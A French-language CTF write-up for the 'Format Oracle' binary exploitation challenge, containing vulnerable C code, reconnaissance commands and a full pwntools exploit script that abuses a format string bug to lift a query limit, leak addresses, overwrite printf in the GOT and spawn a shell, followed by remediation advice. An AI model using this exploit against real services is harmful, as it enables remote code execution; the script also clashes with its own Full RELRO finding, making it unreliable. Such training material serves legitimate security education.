# Format Oracle

| Champ | Valeur |
|-------|--------|
| **Catégorie** | Exploitation binaire |
| **Points** | 300 |
| **Difficulté** | MEDIUM |
| **Auteur** | 610s |

## Description

Service avec une **format string vulnerability** dont la sortie est tronquée à 24 caractères. Malgré la troncature, `%n` incrémente toujours le compteur interne. L'attaque se déroule en deux phases : rendre `queries_remaining` négatif pour lever la limite, puis écraser le GOT pour obtenir un shell.

## Vulnérabilité

```c
// Code vulnérable (reconstitué)
void handle_query(char *user_input) {
    if (queries_remaining <= 0) exit(0);
    char buf[24];
    // La troncature est appliquée APRÈS le passage dans printf
    // printf écrit dans son buffer interne sans contrainte de taille
    snprintf(buf, 24, user_input);   // VULNÉRABLE : user_input passé directement
    printf("%s\n", buf);
    queries_remaining--;
}
```

Malgré la troncature à 24 chars, `%n` écrit dans la mémoire à l'adresse passée en argument.

## Reconnaissance

```bash
nc ctf.ndh.local <PORT>
# Envoyer %p → fuite d'adresse
# Envoyer %p.%p.%p.%p → plusieurs adresses

# checksec
checksec --file=./format_oracle
# PIE: enabled
# RELRO: Full RELRO  ← GOT non modifiable directement
# NX: enabled
```

Chercher les offsets :

```python
from pwn import *
p = remote('ctf.ndh.local', PORT)
# Trouver l'offset de la format string sur la stack
for i in range(1, 30):
    p.sendlineafter(b'> ', f'AAAA.%{i}$p'.encode())
    r = p.recvline()
    if b'41414141' in r:
        print(f"Offset : {i}")
        break
```

## Exploitation

```python
#!/usr/bin/env python3
"""
Exploit - Format Oracle (NDH CTF)
Format string : lever la limite de requêtes, puis écraser printf@GOT.
"""

from pwn import *

elf  = ELF('./format_oracle')
libc = ELF('./libc.so.6')

PIE_OFFSET = 0x1234    # offset depuis la base PIE vers un pointeur leaké (à ajuster)
QR_OFFSET  = 0x4040    # offset de queries_remaining depuis la base PIE
FMT_OFFSET = 15        # offset de la format string sur la stack (à mesurer)

p = remote('ctf.ndh.local', 1337)

# === Requête 1 : leak adresse PIE via %p ===
p.sendlineafter(b'> ', f'%{FMT_OFFSET}$p'.encode())
raw = p.recvline().strip()
pie_leak  = int(raw.split(b'.')[0], 16)
pie_base  = pie_leak - PIE_OFFSET
qr_addr   = pie_base + QR_OFFSET
log.success(f'PIE base @ {hex(pie_base)}')
log.success(f'queries_remaining @ {hex(qr_addr)}')

# === Requête 2 : overwrite queries_remaining avec %n ===
# Écrire 0xffffffff = -1 en int32 → levée de la limite
# Utilisation de pwntools fmtstr_payload
payload = fmtstr_payload(FMT_OFFSET, {qr_addr: 0xffffffff}, write_size='int')
p.sendlineafter(b'> ', payload)
p.recvline()   # sortie tronquée à 24 chars mais %n a quand même eu lieu
log.success('queries_remaining → 0xffffffff (illimité)')

# === Requêtes suivantes : leak libc ===
# (Full RELRO → GOT en lecture seule, utiliser un autre vecteur)
# Ici on suppose que printf@PLT n'est pas protégé ou qu'il y a un autre leak
# Alternative : lire __libc_start_main+243 depuis la stack via %p
p.sendlineafter(b'> ', b'%17$p')   # ajuster l'offset pour pointer sur libc
libc_leak  = int(p.recvline().strip(), 16)
libc_base  = libc_leak - 0x24083   # __libc_start_main+243 offset (à ajuster)
system     = libc_base + libc.sym['system']
log.success(f'libc base @ {hex(libc_base)}')
log.success(f'system    @ {hex(system)}')

# === Écraser printf@GOT si Partial RELRO, sinon utiliser __malloc_hook ===
# Avec Full RELRO : cibler __malloc_hook ou utiliser ret2libc
# (adapter selon les protections réelles du binaire)
printf_got = elf.got['printf']
payload2 = fmtstr_payload(FMT_OFFSET, {printf_got: system})
p.sendlineafter(b'> ', payload2)

# === Déclencher system("/bin/sh") ===
p.sendlineafter(b'> ', b'/bin/sh\x00')
p.interactive()
```

## Remédiation

| Problème | Solution |
|----------|----------|
| Format string | Remplacer `printf(user_input)` par `printf("%s", user_input)` |
| Compteur contournable | Utiliser un type `uint32_t` avec vérification explicite `> 0` ; ne pas se fier à l'overflow |
| Limite de requêtes | Côté sécurité : ne pas donner de rétroaction différente selon l'état de la limite |

## Outils utilisés

- `pwntools` (`fmtstr_payload`, `ELF`, `remote`)
- `pwndbg`

## Flag

```text
NDH{...}
```
